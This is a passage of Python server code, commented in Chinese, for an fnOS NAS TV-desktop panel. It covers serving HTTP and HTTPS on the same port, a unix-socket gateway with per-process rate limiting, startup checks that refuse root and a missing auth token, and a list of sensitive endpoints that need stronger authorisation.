        _P._tv_apps_write(home, apps)
        if fixed_icons:
            _P.log("已为 %d 个应用补上应用中心图标" % fixed_icons)
        if origin_fixed:
            _P.log("已为 %d 条老记录补上来源标记（默认 %d 条 / 手动 %d 条）" % (
                origin_fixed,
                sum(1 for a in apps if a.get("added_by") == _P.TV_ENTRY_DEFAULT),
                sum(1 for a in apps if a.get("added_by") == _P.TV_ENTRY_USER)))
    return False


def _self_signed_cert():
    """飞牛自己那张证书拿不到时，签一张兜底用（只在本机生成一次，长期复用）。"""
    d = _P.os.path.join(_P.PKGETC, "panel-tls")
    crt = _P.os.path.join(d, "panel.crt")
    key = _P.os.path.join(d, "panel.key")
    if _P.os.path.exists(crt) and _P.os.path.exists(key):
        return crt, key
    try:
        _P.os.makedirs(d, mode=0o700, exist_ok=True)
        _P.subprocess.run(
            ["openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes",
             "-keyout", key, "-out", crt, "-days", "3650",
             "-subj", "/O=fnOS/CN=fnOS"],
            check=True, timeout=30,
            stdout=_P.subprocess.DEVNULL, stderr=_P.subprocess.DEVNULL)
        _P.os.chmod(key, 0o600)
        _P.log("面板 TLS：已生成自签证书 %s" % crt)
        return crt, key
    except Exception as exc:                      # noqa: BLE001
        _P.log("面板 TLS：自签证书生成失败（%r），只接受 http" % (exc,))
        return None, None


def _panel_tls_context():
    """面板端口上的 TLS 上下文。

    真机 2026-12-12：别人首次装完，从飞牛 App 里点「飞牛TV桌面」只有一屏
    「192.168.1.22 拒绝连接」。服务本身是好的——同一时刻 curl 18620 回 200，
    5666/5667 的网关入口也回 200。坏在 scheme：App 从 https 的主界面点进来
    会照着套 https，于是去连 https://<nas>:18620，而我们只讲明文 HTTP，
    TLS 握手直接被 RST，浏览器就报「拒绝连接」。同一个地址 http 打开是好的。

    所以在同一个端口上认首字节：0x16 是 TLS ClientHello，就地拿证书握手；
    其余仍按 HTTP 走。证书优先用飞牛自己的那张（cn=fnOS；App 访问 5667 用的
    就是它，说明它不校验主机名），拿不到再自签一张。
    """
    crt, key = "/usr/trim/nginx/conf/server.crt", "/usr/trim/nginx/conf/server.key"
    if not (_P.os.path.exists(crt) and _P.os.path.exists(key)):
        crt, key = _P._self_signed_cert()
    if not (crt and key):
        return None
    try:
        ctx = _P.ssl.SSLContext(_P.ssl.PROTOCOL_TLS_SERVER)
        ctx.load_cert_chain(crt, key)
        _P.log("面板 TLS：已用 %s（同一端口同时接受 http / https）" % crt)
        return ctx
    except Exception as exc:                      # noqa: BLE001
        _P.log("面板 TLS：证书加载失败（%r），只接受 http" % (exc,))
        return None


class _PanelHTTPServer(_P.ThreadingHTTPServer):
    """面板的 TCP 端口：http / https 同端口，外加一个够大的 accept 队列。

    backlog：Linux 默认 5 太窄了。App 打开面板是一口气十几条请求（HTML +
    静态资源 + 那几个轮询接口），服务端稍慢一点，新连接就被内核丢掉，
    客户端看到的是 ERR_CONNECTION_REFUSED——和「面板没起来」一模一样。
    """

    daemon_threads = True
    request_queue_size = 128
    tls_context = None
    services = None

    def get_request(self):
        sock, addr = super().get_request()
        ctx = self.tls_context
        if ctx is None:
            return sock, addr
        head = b""
        try:
            sock.settimeout(10)
            head = sock.recv(1, _P.socket.MSG_PEEK)
        except OSError:
            head = b""
        if head == b"\x16":                       # TLS ClientHello
            try:
                sock.settimeout(None)
                sock = ctx.wrap_socket(sock, server_side=True)
            except (_P.ssl.SSLError, OSError):
                try:
                    sock.close()
                except OSError:
                    pass
                raise OSError("TLS 握手失败")
        else:
            try:
                sock.settimeout(None)
            except OSError:
                pass
        return sock, addr


class _UnixHTTPServer(_P.ThreadingMixIn, _P.UnixStreamServer):
    """
    unix socket 上的 HTTP 服务。

    BaseHTTPRequestHandler 默认按 TCP 处理，client_address 是空字符串时
    address_string() 会索引失败；这里补一个地址字符串，日志照常可打。

    审计 v2 F-19A：原来所有 unix 连接都返回同一个键 ("unix", 0)，
    限速器把它当成「同一个来源」——任何本机进程连续错 5 次密码，
    **别人的**正确登录也会被一起锁掉（本机 DoS，而且日志里分不清是谁）。
    现在用 SO_PEERCRED 拿对端 uid/pid 当键，每个进程独立计数。
    """

    daemon_threads = True
    allow_reuse_address = True
    request_queue_size = 128
    services = None

    # Linux: SO_PEERCRED = 17，struct ucred {pid, uid, gid}
    _SO_PEERCRED = 17

    def get_request(self):
        sock, _ = super().get_request()
        peer = "unix"
        try:
            import struct
            raw = sock.getsockopt(_P.socket.SOL_SOCKET, self._SO_PEERCRED,
                                  struct.calcsize("3i"))
            pid, uid, gid = struct.unpack("3i", raw)
            peer = "unix:%d:%d" % (uid, pid)
        except (OSError, ValueError, ImportError):
            pass
        return sock, (peer, 0)


def _gateway_socket_path():
    """统一网关转发的 unix socket 路径（由 systemd 单元注入）。"""
    path = _P.os.environ.get("FNOS_TV_UNIX_SOCKET") or ""
    if not path:
        path = _P.os.path.join(_P.APPDEST, "app.sock")
    return path


def _serve_gateway_socket(sock_path=None, services=None):
    """在 unix socket 上监听飞牛统一网关（trim_http_cgi）转发的请求。

    app.sock 由面板用户创建、权限 0600（只有 root 的网关进程连得进来）；
    异常退出后 3 秒重建。与 TCP 18620 共存：局域网直连走 18620，手机 App /
    Web UI 走 /app/fnos-desktop/ 网关路径。
    """
    path = sock_path or _gateway_socket_path()
    services = services or _P.get_services()

    def _run():
        while True:
            srv = None
            try:
                _P.os.makedirs(_P.os.path.dirname(path), exist_ok=True)
                try:
                    _P.os.unlink(path)
                except FileNotFoundError:
                    pass
                srv = _UnixHTTPServer(path, _P.Handler)
                srv.services = services
                try:
                    _P.os.chmod(path, 0o600)
                except OSError:
                    pass
                _P.log("应用网关 socket 已启动：%s（prefix=%s）"
                       % (path, _P._path_prefix()))
                srv.serve_forever()
            except Exception as exc:               # noqa: BLE001
                _P.log("应用网关 socket 启动失败：%r（3 秒后重试）" % (exc,))
                if srv is not None:
                    try:
                        srv.server_close()
                    except Exception:              # noqa: BLE001
                        pass
                _P.time.sleep(3)

    th = _P.threading.Thread(target=_run, name="gateway-socket", daemon=True)
    th.start()
    return th


def cmd_serve(args):
    # 面板绝不能以 root 常驻：包用户模式由 cmd/main 用 bwrap 降权启动。
    if _P.am_root() and not _P.PACKAGE_MODE:
        msg = ("面板拒绝以 root 运行：请通过 cmd/main 以包用户模式启动。")
        try:
            _P.log(msg)
        except Exception:                          # noqa: BLE001
            pass
        print(msg, file=_P.sys.stderr)
        return 2
    _P.os.makedirs(_P.PKGVAR, exist_ok=True)
    # 默认凭据先落盘：面板的「默认开启密码」不是靠代码兜底，而是配置里真有
    # 这个值——否则 /api/config 显示不出状态，用户也不知道该拿什么登录。
    _P.ensure_default_panel_cred()

    def _sync_loop():
        while True:
            try:
                _P.sync_new_apps_into_conf()
            except Exception:
                pass
            try:
                _P.boost_mic_capture_gain()
            except Exception:
                pass
            _P.time.sleep(60)

    _P.threading.Thread(target=_sync_loop, name="tv-apps-sync", daemon=True).start()
    # 启动时先同步一次：GET /api/tv-apps 已经改成只读（见该分支注释），
    # 不先在启服务前补一次的话，面板刚起来那 60 秒内看不到新装的应用。
    try:
        _P.sync_new_apps_into_conf()
    except Exception:
        pass
    try:
        _P.sync_live_source_mirror()
    except Exception:
        pass
    try:
        _P.boost_mic_capture_gain(force=True)
    except Exception:
        pass

    # 本机口令的桌面侧镜像写在桌面用户家目录（面板用户无写权限），
    # 交给 helper 同步一次；失败不影响端口服务。
    if _P.PACKAGE_MODE:
        try:
            _P.local_auth.ensure()
        except Exception:                          # noqa: BLE001
            pass
        try:
            import fnos_tv_bundle as _bundle
            _bundle.bootstrap_inside()
        except Exception as _exc:                  # noqa: BLE001
            _P.log("包用户初始化异常：%r" % (_exc,))
    else:
        def _token_sync():
            try:
                _P.helper("local-token", timeout=30)
            except Exception:                      # noqa: BLE001
                pass

        _P.threading.Thread(target=_token_sync, name="local-token", daemon=True).start()

    # 面板每次启动都补一次 Vosk 下载：应用中心升级会重铺 fnos-tv 目录，
    # 但模型在 fnos-tv-voice 不受影响；只有首次装/被手动删掉才会真的下。
    def _vosk_bootstrap():
        try:
            _P.start_vosk_ensure_async()
        except Exception:                          # noqa: BLE001
            pass

    _P.threading.Thread(target=_vosk_bootstrap, name="vosk-bootstrap",
                        daemon=True).start()

    # 遥控器语音指令默认走 SenseVoice；未安装时 serve 启动自动补下，
    # 复用面板下载任务的进度/校验/断点续传（2.7.163 momo 语音失效根因）。
    def _sense_bootstrap():
        try:
            started, why = _P.start_sense_ensure_async()
            if started:
                _P.log("SenseVoice 模型后台下载：已启动")
            elif why and why != "SenseVoice 已就绪":
                _P.log("SenseVoice 模型后台下载未启动：%s" % why)
        except Exception as exc:                   # noqa: BLE001
            _P.log("SenseVoice 模型后台下载启动异常：%r" % (exc,))

    _P.threading.Thread(target=_sense_bootstrap, name="sense-bootstrap",
                        daemon=True).start()

    # 没有 local_auth 就没有本机口令这道闸：宁可起不来，也不裸奔。
    if _P.local_auth is None:
        raise SystemExit("local_auth 模块缺失：安装不完整，面板拒绝启动")
    _tok, _created = _P.local_auth.ensure()
    if not _tok:
        raise SystemExit("本机口令写不进去（%s）：面板拒绝启动" % _P.local_auth.AUTH_PATH)
    _P.log("本机口令就绪：%s（%s）" % (_P.local_auth.AUTH_PATH,
                                  "新建" if _created else "已有"))

    # 统一网关 socket 与 TCP 面板双栈监听：手机 App/Web UI 经 /app/fnos-desktop/
    # 网关路径进来，局域网仍可直接访问 18620。
    services = _P.get_services()
    _serve_gateway_socket(services=services)

    server = _P._PanelHTTPServer(("0.0.0.0", args.port), _P.Handler)
    server.services = services
    server.daemon_threads = True
    server.tls_context = _P._panel_tls_context()
    _P.log("面板服务已启动，端口 %s（tls=%s）"
        % (args.port, "on" if server.tls_context else "off"))
    d = _diag()
    d.event("面板服务启动", "成功", component="panel",
            target="port=%s" % args.port,
            command="panel.py serve --port %s" % args.port,
            detail="pid=%s uid=%s package_mode=%s tls=%s 日志=%s"
            % (os.getpid(), os.getuid(),
               os.environ.get("FNOS_TV_PACKAGE_MODE") == "1",
               "on" if server.tls_context else "off", d.diag_path()))
    try:
        server.serve_forever()
    except Exception as exc:                       # noqa: BLE001
        d.event("面板服务异常退出", "失败", component="panel",
                target="port=%s" % args.port, command="serve_forever",
                error=repr(exc))
        raise


LOCAL_API_PREFIX = "/api/ai/"


LOCAL_APP_PREFIX = "/api/app-start"


LOCAL_VOICE_PREFIX = "/api/tv-voice"


SECRET_PATHS = frozenset((
    "/api/ai/config",          # 改 AI 上游 base/key
    "/api/tts/config",         # 改 TTS 音色（同一类"改配置就变味"的写）
    "/api/app-start",          # 以 root 启动任意已装包
    "/api/install",            # 以 root 装 fpk
    "/api/mediatv/login",      # 写 NAS 账号口令
    "/api/files/login",        # 写文件管理器 NAS 账号口令
    "/api/mediatv/save",       # 写影视服务器地址/凭据
    "/api/music/save",         # 写音乐TV 服务器地址/凭据（原 18631 并入）
    "/api/tv-plugins/upload",  # 审计 FNTV-15：上传即安装插件，等于让桌面
                               # 执行任意 Python，和"装 fpk"同一档
))


SECRET_POST_PATHS = frozenset((
    "/api/tv-plugins",
))


APP_PKG_RE = _P.re.compile(r"^[a-z0-9][a-z0-9._-]{0,63}$")


MUST_CHANGE_PATHS = frozenset((
    "/set-password",
    "/api/panel/change-password",
))
